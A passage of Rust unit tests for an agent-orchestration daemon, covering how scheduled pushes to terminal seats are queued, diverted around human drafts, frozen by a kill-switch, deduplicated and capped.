        s06_turn(&daemon, &job, 1500).await;
        let after = s06_runs(&dir);
        std::fs::write(dir.join("go"), "").unwrap();
        assert_eq!((before, after), (1, 1), "the job was started a second time while its last run still went");
        assert_eq!(s06_until(&daemon, &job, &dir, 2).await, 2, "a run that has ended blocks nobody");
    }

    /// The run is over when its process is: something it left behind may hold its output open for days.
    #[cfg(unix)]
    #[tokio::test(flavor = "current_thread")]
    async fn s06_3_the_open_output_of_an_ended_run_blocks_nobody() {
        let daemon = test_daemon();
        let (job, dir) = s06_job("s06-3", &format!("{{ ( {S06_WAITS} ) & }}"));
        let first = tokio::spawn(fire(Arc::clone(&daemon), job.clone()));
        // `first` has only been handed over: without this wait the next turn would begin the first run, and `first` would be skipped
        for _ in 0..200 {
            if s06_runs(&dir) == 1 { break; }
            tokio::time::sleep(Duration::from_millis(20)).await;
        }
        assert_eq!(s06_runs(&dir), 1, "control: the first run has begun");
        let runs = s06_until(&daemon, &job, &dir, 2).await;
        let waits = !first.is_finished();
        std::fs::write(dir.join("go"), "").unwrap();
        assert!(waits, "control: the first turn still waits for the open output");
        assert!(runs >= 2, "an ended run blocked the next turn: {runs} runs");
    }

    /// A one-shot (`at`) has left the file when it fires: a skipped turn would be the loss of it.
    #[cfg(unix)]
    #[tokio::test(flavor = "current_thread")]
    async fn s06_4_a_one_shot_is_never_skipped() {
        let daemon = test_daemon();
        let (mut job, dir) = s06_job("s06-4", S06_WAITS);
        job.at = Some(1);
        s06_turn(&daemon, &job, 1000).await;
        s06_turn(&daemon, &job, 1000).await;
        let runs = s06_until(&daemon, &job, &dir, 2).await;
        std::fs::write(dir.join("go"), "").unwrap();
        assert!(runs >= 2, "a one-shot was lost: {runs} runs");
    }
}

// ═══════════ ★(0.14.42 · 설계 H2) 스케줄 직접 push — 하드축 양성 관측 시에만 큐 우회 ═══════════
#[cfg(test)]
mod h2_schedule_hold_tests {
    use super::*;
    use crate::governance::{h_ledger_count, h_paint, HKnobGuard, H_DRAFT_SCREEN, H_IDLE_SCREEN};
    use serde_json::json;
    use std::sync::atomic::Ordering;

    fn rig(tag: &str) -> (Arc<Daemon>, Arc<crate::state::Surface>) {
        rig_role(tag, "master")
    }

    /// ★(0.14.56 · P1 · head ruling on Q-suites-17-pins 5fffe0d9) The residue cells sit on a NON-master claude seat: on a
    /// master/CEO, D9 turns an off-seat non-owner send into one queue job, so the residue they study cannot arise there
    /// (`h2_d9_master_off_seat_send_leaves_no_residue` shows that form).
    fn rig_role(tag: &str, role: &str) -> (Arc<Daemon>, Arc<crate::state::Surface>) {
        crate::delivery::tests::isolate_state_dir_for_thread(tag);
        let daemon = super::tests::test_daemon();
        let s = daemon
            .create_surface(None, Some("sleep 30".into()), None, Some(role.into()), 24, 80)
            .expect("좌석");
        daemon.roles.lock().unwrap().insert(role.into(), s.id);
        daemon.surfaces.lock().unwrap().insert(s.id, s.clone());
        *s.agent_meta.lock().unwrap() = Some(("claude".into(), "/usr/local/bin/claude".into()));
        std::thread::sleep(std::time::Duration::from_millis(300));
        (daemon, s)
    }

    fn job(v: serde_json::Value) -> Job {
        serde_json::from_value(v).expect("잡")
    }

    fn periodic(id: &str, every: u64) -> Job {
        job(json!({"id": id, "every_minutes": every, "action": "push", "to": "master", "text": "x"}))
    }

    fn queue(s: &Arc<crate::state::Surface>) -> Vec<crate::state::QueueEntry> {
        s.pending_queue.lock().unwrap().iter().cloned().collect()
    }

    fn done(s: &Arc<crate::state::Surface>) {
        let _ = s.child.lock().unwrap().kill();
    }

    /// 직접 주입 뒤 writer(본문 → 500ms → CR)와 PTY 에코가 끝나기를 기다린다 — 다음 화면을 그리기 전에.
    fn settle() {
        std::thread::sleep(std::time::Duration::from_millis(900));
    }

    /// [H2] 마커 좌석 화면에 초안이 **양성 관측**되면 직접 주입하지 않고 좌석 큐로 우회한다.
    /// RED(HEAD): "pushed" + 주입(원장 schedule 1).
    #[test]
    #[cfg_attr(not(unix), ignore = "윈도우 기본 H 마스크는 draft 축을 끈다(hold_axes_default(true)) — 이 검체는 유닉스 기본(draft 축) 동작을 본다")]
    fn h2_role_push_diverts_on_observed_draft() {
        let (d, s) = rig("h2-draft");
        h_paint(&s, H_DRAFT_SCREEN);
        let j = periodic("heartbeat-5m", 5);
        let got = deliver_push(&d, &j, s.id, "[heartbeat] 5분 보고", None);
        assert_eq!(got, Ok("queued(gate:draft)"), "초안 위에 직접 주입했다(초안 병합)");
        assert_eq!(h_ledger_count(&d, "schedule"), 0, "원장 schedule 기록 = 직접 주입이 있었다");
        let q = queue(&s);
        assert_eq!(q.len(), 1);
        assert_eq!(q[0].origin, "schedule");
        assert_eq!(q[0].from.as_deref(), Some("schedule:heartbeat-5m"));
        assert_eq!(q[0].ttl_secs, Some(300), "주기 잡 우회 항목 TTL = 주기");
        assert_eq!(classify_fire_result(&Ok("queued(gate:draft) to master".into())), JobResultKind::Queued);
        done(&s);
    }

    /// [H2] 사람 입력 10s 전 → queued(gate:human) · quiescing → queued(gate:quiescing)(이후 틱은 H1 이 보류한다).
    /// RED(HEAD): pushed.
    #[test]
    fn h2_role_push_diverts_on_human_30s_and_quiescing() {
        let (d, s) = rig("h2-human");
        h_paint(&s, H_IDLE_SCREEN);
        *s.last_human_input.lock().unwrap() = Some(std::time::Instant::now() - std::time::Duration::from_secs(10));
        let j = periodic("hb", 5);
        assert_eq!(deliver_push(&d, &j, s.id, "[heartbeat] a", None), Ok("queued(gate:human)"));
        *s.last_human_input.lock().unwrap() = None;
        *s.agent_status.lock().unwrap() = Some(crate::state::AgentStatus {
            state: "quiescing".into(),
            context_pct: None,
            task: None,
            updated_at: now_epoch(),
        });
        // ★(R1-F3) 같은 잡은 대기 1회분이라(적재 중복 제거) 둘째 축은 다른 잡으로 잰다.
        assert_eq!(deliver_push(&d, &j, s.id, "[heartbeat] b", None), Ok("queued(dedup)"));
        assert_eq!(deliver_push(&d, &periodic("hb2", 5), s.id, "[heartbeat] b", None), Ok("queued(gate:quiescing)"));
        assert_eq!(h_ledger_count(&d, "schedule"), 0, "창 안 직접 주입 0");
        assert_eq!(queue(&s).len(), 2);
        // 사람 흔적이 30s 를 넘겼고 quiescing 이 풀리면 종전 직접 주입.
        *s.agent_status.lock().unwrap() = None;
        *s.last_human_input.lock().unwrap() = Some(std::time::Instant::now() - std::time::Duration::from_secs(40));
        assert_eq!(deliver_push(&d, &j, s.id, "[heartbeat] c", None), Ok("pushed"));
        assert_eq!(h_ledger_count(&d, "schedule"), 1);
        done(&s);
    }

    /// [H2 ⓒ] 틱(pause 확인)과 push 사이에 kill-switch 가 켜지면 Err(delivery_frozen) — 주입 0 · 큐 0.
    /// via_queue 의 Frozen 과 같은 규약. RED(HEAD): pushed.
    #[test]
    fn h2_pause_between_tick_and_push_is_error() {
        let (d, s) = rig("h2-pause");
        h_paint(&s, H_IDLE_SCREEN);
        d.paused.store(true, Ordering::Relaxed);
        let err = deliver_push(&d, &periodic("hb", 5), s.id, "[heartbeat] x", None)
            .expect_err("pause 중에 직접 주입했다(kill-switch 구멍 ⓒ)");
        assert!(err.starts_with("delivery_frozen"), "{err}");
        assert_eq!(classify_fire_result(&Err(err)), JobResultKind::Error);
        assert_eq!(h_ledger_count(&d, "schedule"), 0);
        assert!(queue(&s).is_empty());
        // fresh 잡도 pause 를 다시 본다.
        let fresh = job(json!({"id": "f", "action": "push", "to": "master", "text": "x", "fresh": true,
                               "launch": {"role": "worker", "agent": "claude"}}));
        assert!(deliver_push(&d, &fresh, s.id, "[schedule f] x", None).is_err());
        d.paused.store(false, Ordering::Relaxed);
        done(&s);
    }

    /// [H2 생명선 · 음성 · ③ 가드] 관측 불능 좌석은 종전 직접 주입 그대로다 — 마커 없음 · 프롬프트 미관측 ·
    /// alt-screen 파손 · pending=5 ∧ 커서행 미관측. 전후 GREEN.
    #[test]
    fn h2_unobservable_seat_stays_direct() {
        let (d, s) = rig("h2-lifeline");
        let j = periodic("hb", 1);
        let mut n = 0;
        let mut expect_direct = |label: &str| {
            n += 1;
            assert_eq!(deliver_push(&d, &j, s.id, "[heartbeat] 생명선", None), Ok("pushed"), "{label}");
            assert_eq!(h_ledger_count(&d, "schedule"), n, "{label}: 직접 주입 원장");
            assert!(queue(&s).is_empty(), "{label}: 큐로 우회했다(관측 불능은 보류 근거가 아니다)");
            settle();
        };
        // ① 마커 없는 좌석(어댑터 미등록 = 맨 셸 등급).
        *s.agent_meta.lock().unwrap() = None;
        h_paint(&s, H_DRAFT_SCREEN);
        expect_direct("마커 없음");
        *s.agent_meta.lock().unwrap() = Some(("claude".into(), "/usr/local/bin/claude".into()));
        // ② prompt_unknown — 커서행에 마커가 없다.
        h_paint(&s, "● 출력만 있는 화면\n다른 행");
        expect_direct("prompt_unknown");
        // ③ alt-screen 파손 — 전체화면 쓰레기.
        s.alt_screen.store(true, Ordering::Relaxed);
        h_paint(&s, "▒▒▒ 깨진 전체화면 ▒▒▒");
        expect_direct("alt-screen 파손");
        s.alt_screen.store(false, Ordering::Relaxed);
        // ④ stale 계수 단독(pending=5 ∧ line None).
        s.pending_input_bytes.store(5, Ordering::Relaxed);
        h_paint(&s, "● 렌더 잔상");
        expect_direct("pending=5 ∧ line None");
        done(&s);
    }

    /// ★(리뷰 F1 · ③) 워커가 `cys send` 뒤 Return 을 잊어 master 입력줄에 **기계 잔여**(검증 발신자 본문 · owner 세대
    /// 일치)가 남았다 — 스케줄 직접 push 는 큐로 우회하지 않고 종전처럼 직접 주입한다. 큐는 입력줄 점유를 스스로 풀지
    /// 않아 우회 항목이 TTL 까지 서고 다음 회차도 같은 길을 간다(heartbeat·wakeup 무기한 침묵). 병합 제출이 유일한
    /// 자가치유 경로다(pre-H 동작). 음성 대조: 같은 화면이 사람 초안이면 종전대로 우회. RED(HEAD): queued(gate:draft).
    #[test]
    #[cfg_attr(not(unix), ignore = "윈도우 기본 H 마스크는 draft 축을 끈다(hold_axes_default(true)) — 이 검체는 유닉스 기본(draft 축) 동작을 본다")]
    fn h2_machine_residue_stays_direct() {
        let (d, s) = rig("h2-residue");
        s.apply_pending_input(b"WORKER-REPORT residue text", crate::governance::InputOrigin::Machine);
        s.mark_pending_owner(9);
        h_paint(&s, "● 작업 로그 한 줄\n────────────────────\n❯ WORKER-REPORT residue text");
        let j = periodic("heartbeat-5m", 5);
        assert_eq!(
            deliver_push(&d, &j, s.id, "[heartbeat] 5분 보고", None),
            Ok("pushed"),
            "기계 잔여 위에서 큐로 우회했다 — 푸는 주체 없는 보류(③ 자가치유 전멸)"
        );
        assert_eq!(h_ledger_count(&d, "schedule"), 1, "직접 주입 원장");
        assert!(queue(&s).is_empty(), "우회 항목이 남았다");
        // 앞 주입의 붙여넣기 창(본문 → 500ms → CR)과 렌더 settle 이 지나도록 기다린다.
        std::thread::sleep(std::time::Duration::from_millis(1600));
        s.clear_pending_input();
        s.apply_pending_input("오너가 쓰다 둔 초안".as_bytes(), crate::governance::InputOrigin::Human);
        h_paint(&s, H_DRAFT_SCREEN);
        assert_eq!(deliver_push(&d, &j, s.id, "[heartbeat] 5분 보고", None), Ok("queued(gate:draft)"), "사람 초안은 종전대로 우회");
        assert_eq!(h_ledger_count(&d, "schedule"), 1);
        done(&s);
    }

    /// ★(리뷰 RR1-F1-XSOCK · RV1-CS-F1-CLAIMED · ③) **좌석 밖** 발신자의 Return 누락 잔여 — 교차 소켓 CEO·부서장(자기신고
    /// from · Claimed)과 데몬 command 잡 push_line(from 없음) — 위에서도 스케줄 직접 push 는 큐로 우회하지 않는다(pre-H 병합
    /// 제출이 유일한 자가치유). 잔여는 실제 핸들러(`dispatch` · peer pid 결측)로 만든다. 음성 대조: GUI 모양 삽입(human +
    /// machine_origin + 오너 토큰) 잔여는 종전대로 우회. RED(HEAD f1b1a7e8): Claimed·익명 모두 queued(gate:draft).
    #[test]
    #[cfg_attr(not(unix), ignore = "윈도우 기본 H 마스크는 draft 축을 끈다(hold_axes_default(true)) — 이 검체는 유닉스 기본(draft 축) 동작을 본다")]
    fn h2_cross_socket_residue_stays_direct() {
        let pack = crate::governance::HOutsidePack::new(); // 좌석보다 먼저(락 대기 중 좌석 만료 방지)
        // Intent kept: an off-seat sender's residue never diverts the push to the queue (fatal risk 3) - on a worker seat (head 5fffe0d9).
        let (d, s) = rig_role("h2-xsock", "worker-1");
        let tok = d.operator_token.clone().expect("데몬 토큰");
        let j = periodic("heartbeat-5m", 5);
        let leave = |body: &str, extra: serde_json::Value| {
            s.clear_pending_input();
            *s.last_human_input.lock().unwrap() = None;
            h_paint(&s, crate::governance::H_IDLE_SCREEN);
            crate::governance::h_send_outside(&pack, &d, s.id, body, extra);
            std::thread::sleep(std::time::Duration::from_millis(200));
            *s.last_human_input.lock().unwrap() = None;
            h_paint(&s, &crate::governance::h_residue_screen(body));
        };
        for (label, extra) in [("claimed", json!({"from": 900})), ("unattributed", json!({}))] {
            leave(&format!("XSOCK-{label} residue"), extra);
            assert_eq!(
                deliver_push(&d, &j, s.id, "[heartbeat] 5분 보고", None),
                Ok("pushed"),
                "{label}: 좌석 밖 발신자의 잔여 위에서 큐로 우회했다 — input_pending 무기한(③ 자가치유 전멸)"
            );
            assert!(queue(&s).is_empty(), "{label}: 우회 항목이 남았다");
            // 앞 주입의 붙여넣기 창(본문 → 500ms → CR)과 렌더 settle 이 지나도록 기다린다.
            std::thread::sleep(std::time::Duration::from_millis(1600));
        }
        assert_eq!(h_ledger_count(&d, "schedule"), 2, "직접 주입 원장 2");
        // 음성 대조 — GUI 모양 삽입(오너 클릭)은 사람 의도 = 종전대로 우회.
        leave("GUI insert", json!({"human": true, "machine_origin": true, "owner_token": tok}));
        assert_eq!(
            deliver_push(&d, &j, s.id, "[heartbeat] 5분 보고", None),
            Ok("queued(gate:draft)"),
            "GUI 삽입을 기계 잔여로 봤다"
        );
        assert_eq!(h_ledger_count(&d, "schedule"), 2);
        done(&s);
    }

    fn events(d: &Arc<Daemon>, name: &str) -> Vec<serde_json::Value> {
        d.bus.tail(5000).into_iter().filter(|e| e["name"] == name).collect()
    }

    /// ★(0.14.56 · P1 D9 · head ruling on Q-suites-17-pins 5fffe0d9) The master form of the residue cells: an off-seat non-owner
    /// send into a master is ONE queue job at receipt (nothing typed, so no residue exists for a push to merge or divert over),
    /// and a bare Return from a caller holding no ticket is refused with 0 bytes.
    #[test]
    fn h2_d9_master_off_seat_send_leaves_no_residue() {
        let _pack = crate::governance::HOutsidePack::new(); // as the other residue cells: before the seat
        let (d, s) = rig("h2-d9-master");
        h_paint(&s, H_IDLE_SCREEN);
        let g0 = s.input_gen.load(Ordering::Acquire);
        let params = json!({"surface_id": s.id, "text": "XSOCK-master residue", "queued": false, "quiet": true, "from": 900});
        let r = match crate::handlers::dispatch(&d, cys::Request { id: json!(1), method: "surface.send_text".into(), params }, Some(std::process::id())) {
            crate::handlers::Reply::Single(v) => v,
            _ => panic!("single reply"),
        };
        assert_eq!(r["result"]["converted"], json!("one_job"), "the off-seat send is one queue job: {r}");
        assert_eq!(queue(&s).len(), 1, "one item: body + its own submit");
        assert_eq!(s.input_gen.load(Ordering::Acquire), g0, "nothing typed at receipt - no residue");
        assert_eq!(s.pending_input_bytes.load(Ordering::Relaxed), 0);
        let k = match crate::handlers::dispatch(
            &d,
            cys::Request { id: json!(2), method: "surface.send_key".into(), params: json!({"surface_id": s.id, "key": "Return"}) },
            None,
        ) {
            crate::handlers::Reply::Single(v) => v,
            _ => panic!("single reply"),
        };
        assert_eq!(k["error"]["code"], json!("composer_key_denied"), "a bare Return with no ticket is refused: {k}");
        assert_eq!(s.input_gen.load(Ordering::Acquire), g0, "0 bytes");
        done(&s);
    }

    /// ★(R3SH-1 · S1 모양) 기계가 본문과 **CR 까지** 보냈는데 TUI 가 그 Return 을 먹어 입력줄에 잔여가 남았다 — CR 이
    /// 계수·세대를 되돌려 owner 각인이 결측이 된 상태다. 그래도 H2 는 큐로 우회하지 않고 종전(pre-H)처럼 직접 주입해 잔여를
    /// 병합 제출한다(마지막 기계 본문의 꼬리로 입력줄이 완전히 설명됨 ∧ 그 뒤 사람 입력 없음 ∧ 사람 바이트 0).
    /// 음성 대조: 같은 잔여 뒤에 사람이 한 글자라도 치면(입력 시각이 기록보다 뒤) 종전대로 우회.
    /// RED(HEAD 1b614e47): queued(gate:draft) — heartbeat·wakeup 무기한 정체(③).
    #[test]
    #[cfg_attr(not(unix), ignore = "윈도우 기본 H 마스크는 draft 축을 끈다(hold_axes_default(true)) — 이 검체는 유닉스 기본(draft 축) 동작을 본다")]
    fn h2_swallowed_return_residue_stays_direct() {
        let pack = crate::governance::HOutsidePack::new();
        // Intent kept: a swallowed-Return machine residue is merged by the direct push, not queued forever - on a worker seat (head 5fffe0d9).
        let (d, s) = rig_role("h2-swallowed", "worker-1");
        let body = "WORKER-REPORT swallowed-return body";
        h_paint(&s, H_IDLE_SCREEN);
        crate::governance::h_send_outside(&pack, &d, s.id, body, json!({}));
        // 짝 Return(CR) — 데몬은 제출로 계상한다(계수 0 · 세대 +1 → owner 결측).
        let r = match crate::handlers::dispatch(
            &d,
            cys::Request { id: json!(2), method: "surface.send_key".into(),
                           params: json!({"surface_id": s.id, "key": "Return"}) },
            None,
        ) {
            crate::handlers::Reply::Single(v) => v,
            _ => panic!("single reply"),
        };
        assert_eq!(r["ok"], json!(true), "전제: Return 이 쓰여야 한다: {r}");
        std::thread::sleep(std::time::Duration::from_millis(300));
        assert_eq!(s.pending_input_bytes.load(Ordering::Relaxed), 0, "전제: CR 뒤 계수 0");
        assert!(s.pending_input_owner().is_none(), "전제: CR 뒤 owner 결측");
        // TUI 가 Enter 를 먹었다 — 입력줄에 본문이 그대로 남았다.
        *s.last_human_input.lock().unwrap() = None;
        h_paint(&s, &crate::governance::h_residue_screen(body));
        let j = periodic("hb-5m", 5);
        assert_eq!(
            deliver_push(&d, &j, s.id, "[heartbeat] 5분 보고", None),
            Ok("pushed"),
            "CR 이 삼켜진 기계 잔여 위에서 큐로 우회했다 — 푸는 주체 없는 무기한 보류(③)"
        );
        assert!(queue(&s).is_empty(), "우회 항목이 남았다");
        assert!(
            events(&d, "machine_inject.machine_residue").iter().any(|e| e["payload"]["basis"] == "submitted_body"),
            "잔여 귀속이 드러나지 않았다"
        );
        std::thread::sleep(std::time::Duration::from_millis(1600));
        // 음성 대조 — 같은 잔여에 사람 손이 닿았다(입력 시각이 기계 기록보다 뒤).
        *s.last_human_input.lock().unwrap() = Some(std::time::Instant::now() - std::time::Duration::from_secs(60));
        h_paint(&s, &crate::governance::h_residue_screen(body));
        assert_eq!(
            deliver_push(&d, &periodic("hb-other", 5), s.id, "[heartbeat] 5분 보고", None),
            Ok("queued(gate:draft)"),
            "사람이 손댄 뒤의 입력줄을 기계 잔여로 봤다"
        );
        done(&s);
    }

    /// ★(R3SH-1 · S2 모양) 큐가 배달한 데몬 Inject 의 CR 이 삼켜졌다(데몬 자신의 붙여넣기 잔여 · owner 없음) — 붙여넣기 창
    /// (500ms)이 지난 뒤에도 H2 는 직접 주입한다. 음성 대조: 입력줄에 기계 본문 **앞에** 다른 글자가 섞였으면(꼬리 일치 아님) 우회.
    #[test]
    #[cfg_attr(not(unix), ignore = "윈도우 기본 H 마스크는 draft 축을 끈다(hold_axes_default(true)) — 이 검체는 유닉스 기본(draft 축) 동작을 본다")]
    fn h2_swallowed_inject_residue_stays_direct() {
        let (d, s) = rig("h2-inject-residue");
        let body = "[RESUME] 이전 세션 복원 — TODO 를 읽고 이어서 진행";
        s.write_tx
            .send(crate::state::WriteReq::Inject { text: body.into(), cr_delay_ms: 50, clear_first: false, guard: None })
            .expect("writer");
        std::thread::sleep(std::time::Duration::from_millis(900));
        s.set_pending_input(0); // 큐 Inject 경로와 같다(제출로 계상).
        *s.last_human_input.lock().unwrap() = None;
        h_paint(&s, &crate::governance::h_residue_screen(body));
        assert_eq!(
            deliver_push(&d, &periodic("hb-inject", 5), s.id, "[heartbeat] 5분 보고", None),
            Ok("pushed"),
            "데몬 Inject 잔여 위에서 큐로 우회했다(③)"
        );
        std::thread::sleep(std::time::Duration::from_millis(1600));
        // 음성 대조 — 입력줄이 기계 본문으로 **완전히** 설명되지 않는다(앞에 다른 글자).
        s.write_tx
            .send(crate::state::WriteReq::Inject { text: body.into(), cr_delay_ms: 50, clear_first: false, guard: None })
            .expect("writer");
        std::thread::sleep(std::time::Duration::from_millis(900));
        s.set_pending_input(0);
        h_paint(&s, &crate::governance::h_residue_screen(&format!("오너 메모 {body}")));
        assert_eq!(
            deliver_push(&d, &periodic("hb-inject-2", 5), s.id, "[heartbeat] 5분 보고", None),
            Ok("queued(gate:draft)"),
            "기계 본문으로 설명되지 않는 입력줄을 잔여로 봤다"
        );
        done(&s);
    }

    /// ★(R3SH-1 유계 폴백) 입증하지 못한 **기계 모양** 초안(사람 바이트 0 · 출처 불명 — 예: 붙여넣기 자리표시 `[Pasted text #1]`
    /// 가 남은 composer)이 같은 입력 세대로 사람 입력 없이 이어지면, 같은 주기 잡은 두 회차까지만 우회하고 세 번째 회차에
    /// 종전(pre-H)처럼 직접 주입한다(`schedule.draft_fallback` 1회). 음성 대조: 사람 바이트가 있는 초안(오너가 친 글자)은
    /// 몇 회차가 지나도 폴백하지 않는다(R3SH-2 — 오너 결재 대기 · 가시화만).
    #[test]
    #[cfg_attr(not(unix), ignore = "윈도우 기본 H 마스크는 draft 축을 끈다(hold_axes_default(true)) — 이 검체는 유닉스 기본(draft 축) 동작을 본다")]
    fn h2_unproven_machine_draft_falls_back_after_bounded_diverts() {
        let (d, s) = rig("h2-fallback");
        h_paint(&s, &crate::governance::h_residue_screen("[Pasted text #1 +12 lines]"));
        *s.last_human_input.lock().unwrap() = None;
        let j = periodic("hb-fb", 1);
        assert_eq!(deliver_push(&d, &j, s.id, "[heartbeat] 1", None), Ok("queued(gate:draft)"));
        assert_eq!(deliver_push(&d, &j, s.id, "[heartbeat] 2", None), Ok("queued(dedup)"), "같은 잡 대기는 1회분");
        assert_eq!(
            deliver_push(&d, &j, s.id, "[heartbeat] 3", None),
            Ok("pushed"),
            "입증 못 한 기계 모양 초안 위에서 무기한 우회한다(③ — 유계 폴백 부재)"
        );
        assert_eq!(events(&d, "schedule.draft_fallback").len(), 1, "폴백 사실이 드러나지 않았다");
        std::thread::sleep(std::time::Duration::from_millis(1600));
        // 음성 대조 — 사람이 친 초안(사람 바이트 > 0).
        s.clear_pending_input();
        s.apply_pending_input("오너가 쓰다 둔 초안".as_bytes(), crate::governance::InputOrigin::Human);
        *s.last_human_input.lock().unwrap() = Some(std::time::Instant::now() - std::time::Duration::from_secs(120));
        h_paint(&s, H_DRAFT_SCREEN);
        let jh = periodic("hb-human", 1);
        for n in 0..5 {
            let r = deliver_push(&d, &jh, s.id, "[heartbeat] h", None);
            assert!(matches!(r, Ok("queued(gate:draft)") | Ok("queued(dedup)")), "#{n}: 오너 초안 위에 직접 주입했다: {r:?}");
        }
        done(&s);
    }

    /// ★(R1-F3) 같은 잡의 우회 항목은 좌석 큐에 **1건만** 선다 — 주기 경계 발화가 만료 패스보다 먼저 와도 공존하지 않는다.
    /// 주기 잡 30개 × 2회차 = 깊이 30(보호선 50 미만 · schedule.error 0). RED(HEAD): 2회차 20건 적재 후 10건 queue_full.
    #[test]
    fn h2_same_job_divert_is_one_pending_entry() {
        let (d, s) = rig("h2-dedup");
        h_paint(&s, cys::first_run_gates::fixtures::LIVE_PERMISSION_PROMPT);
        for round in 0..2 {
            for i in 0..30 {
                let r = deliver_push(&d, &periodic(&format!("hb-{i}"), 1), s.id, "[heartbeat] 모달", None);
                assert!(r.is_ok(), "회차 {round} 잡 {i}: {r:?}");
            }
        }
        let q = queue(&s);
        assert_eq!(q.len(), 30, "같은 잡의 우회 항목이 공존한다(대기 1회분 불변식 위반)");
        let mut froms: Vec<_> = q.iter().filter_map(|e| e.from.clone()).collect();
        froms.sort();
        froms.dedup();
        assert_eq!(froms.len(), 30);
        done(&s);
    }

    /// ★(R3SH-2 (c)) 초안 우회가 기아 임계(기본 600s) 이상 이어지면 `queue.starved` 를 보류 에피소드마다 1회 낸다 —
    /// 우회 항목은 TTL ≤ 주기로 만료·재적재되므로 틱의 머리 나이 경보가 영영 나지 않았다(오너 부재 중 무음 정지).
    #[test]
    #[cfg_attr(not(unix), ignore = "윈도우 기본 H 마스크는 draft 축을 끈다(hold_axes_default(true)) — 이 검체는 유닉스 기본(draft 축) 동작을 본다")]
    fn h2_long_draft_hold_is_visible_as_starved() {
        let (d, s) = rig("h2-starved");
        s.apply_pending_input("오너가 쓰다 둔 초안".as_bytes(), crate::governance::InputOrigin::Human);
        *s.last_human_input.lock().unwrap() = Some(std::time::Instant::now() - std::time::Duration::from_secs(900));
        h_paint(&s, H_DRAFT_SCREEN);
        let j = periodic("hb-starve", 5);
        assert_eq!(deliver_push(&d, &j, s.id, "[heartbeat] 1", None), Ok("queued(gate:draft)"));
        assert!(events(&d, "queue.starved").is_empty(), "임계 전에 기아 경보가 났다");
        // 보류가 임계를 넘겼다(기록 시작 시각을 과거로).
        {
            let mut m = draft_diverts().lock().unwrap();
            let rec = m.get_mut(&(d.socket_path.clone(), s.id, "hb-starve".to_string())).expect("추적 기록");
            rec.since = std::time::Instant::now() - std::time::Duration::from_secs(700);
        }
        s.pending_queue.lock().unwrap().clear();
        assert_eq!(deliver_push(&d, &j, s.id, "[heartbeat] 2", None), Ok("queued(gate:draft)"));
        assert_eq!(deliver_push(&d, &j, s.id, "[heartbeat] 3", None), Ok("queued(dedup)"));
        let st = events(&d, "queue.starved");
        assert_eq!(st.len(), 1, "초안 우회 장기 보류가 기아로 드러나지 않았다(또는 중복): {st:?}");
        assert!(st[0]["payload"]["blocked_by"].as_str().unwrap_or("").contains("gate:draft"));
        done(&s);
    }

    /// ★(R3SH-5 ②) 틱의 pause 확인과 push 사이에 동결로 끝난 원샷은 파일에 되돌려진다(at+1 · 해제 뒤 재발화).
    #[test]
    fn frozen_oneshot_is_requeued_to_file() {
        let (d, s) = rig("h2-oneshot-requeue");
        let dir = std::env::temp_dir().join(format!("cys-oneshot-requeue-{}", std::process::id()));
        let _ = std::fs::create_dir_all(&dir);
        let path = dir.join("schedule.json");
        std::fs::write(&path, r#"{"jobs": [{"id": "other", "every_minutes": 5, "action": "push", "to": "master", "text": "x"}]}"#)
            .unwrap();
        let wake = job(json!({"id": "wake-1", "at": 1_900_000_000i64, "action": "push", "to": "master", "text": "[wakeup] 다음"}));
        requeue_oneshot_after_frozen_at(&d, &path, &wake);
        let root: serde_json::Value = serde_json::from_str(&std::fs::read_to_string(&path).unwrap()).unwrap();
        let back = root["jobs"].as_array().unwrap().iter().find(|j| j["id"] == "wake-1").cloned().expect("되돌린 원샷");
        assert_eq!(back["at"], json!(1_900_000_001i64));
        assert!(root["jobs"].as_array().unwrap().iter().any(|j| j["id"] == "other"), "다른 잡을 잃었다");
        // 멱등 — 같은 id 가 있으면 다시 넣지 않는다.
        requeue_oneshot_after_frozen_at(&d, &path, &wake);
        let root: serde_json::Value = serde_json::from_str(&std::fs::read_to_string(&path).unwrap()).unwrap();
        assert_eq!(root["jobs"].as_array().unwrap().iter().filter(|j| j["id"] == "wake-1").count(), 1);
        // 주기 잡은 대상이 아니다.
        requeue_oneshot_after_frozen_at(&d, &path, &periodic("p", 5));
        assert!(!root["jobs"].as_array().unwrap().iter().any(|j| j["id"] == "p"));
        crate::state::test_stop_daemon(&d);
        let _ = std::fs::remove_dir_all(&dir);
        done(&s);
    }

    /// [H2 잔여 핀] busy(작업 중) 좌석은 막지 않는다 — §8 안에서 막는 유일한 방법(큐 보류)이 ③ 위험을 만든다.
    #[test]
    fn h2_busy_seat_stays_direct() {
        let (d, s) = rig("h2-busy");
        h_paint(&s, "✻ Working… (esc to interrupt)\n────────────────────\n❯ ");
        assert_eq!(deliver_push(&d, &periodic("hb", 5), s.id, "[heartbeat] busy", None), Ok("pushed"));
        assert_eq!(h_ledger_count(&d, "schedule"), 1);
        done(&s);
    }

    /// [H2 검토 1] 우회 적재는 보호선 50(전체 깊이)까지만 — 51번째 우회는 Err(queue_full) → schedule.error.
    /// 그 상태에서도 CLI `send --queued`·`send-key Return --queued` 는 수락된다(CLI 몫 50칸 보존).
    /// RED(HEAD): 모달 우회가 100 까지 차지한다.
    #[test]
    fn h2_fallback_headroom_keeps_cli_room() {
        let _g = crate::governance::PACK_ENV_LOCK.lock().unwrap_or_else(|e| e.into_inner());
        // Intent kept: the 50-item divert cap leaves room for CLI --queued text and Return - on a worker seat, where a bare queued
        // Return is not a D9 refusal (head 5fffe0d9).
        let (d, s) = rig_role("h2-headroom", "worker-1");
        h_paint(&s, cys::first_run_gates::fixtures::LIVE_PERMISSION_PROMPT);
        for i in 0..50 {
            let j = periodic(&format!("hb-{i}"), 5);
            assert_eq!(deliver_push(&d, &j, s.id, "[heartbeat] 모달 우회", None), Ok("queued(modal)"), "#{i}");
        }
        assert_eq!(queue(&s).len(), 50);
        let err = deliver_push(&d, &periodic("hb-50", 5), s.id, "[heartbeat] 51", None)
            .expect_err("우회 적재가 보호선 50 을 넘었다(CLI --queued 몫 잠식)");
        assert!(err.contains("queue_full"), "{err}");
        assert_eq!(classify_fire_result(&Err(err)), JobResultKind::Error);
        let rpc = |method: &str, params: serde_json::Value| -> serde_json::Value {
            match crate::handlers::dispatch(&d, cys::Request { id: json!(1), method: method.into(), params }, None) {
                crate::handlers::Reply::Single(v) => v,
                _ => panic!("single reply"),
            }
        };
        let r = rpc("surface.send_text", json!({"surface_id": s.id, "text": "워커 보고", "queued": true}));
        assert_eq!(r["ok"], json!(true), "CLI send --queued 가 거절됐다: {r}");
        let r = rpc("surface.send_key", json!({"surface_id": s.id, "key": "Return", "queued": true}));
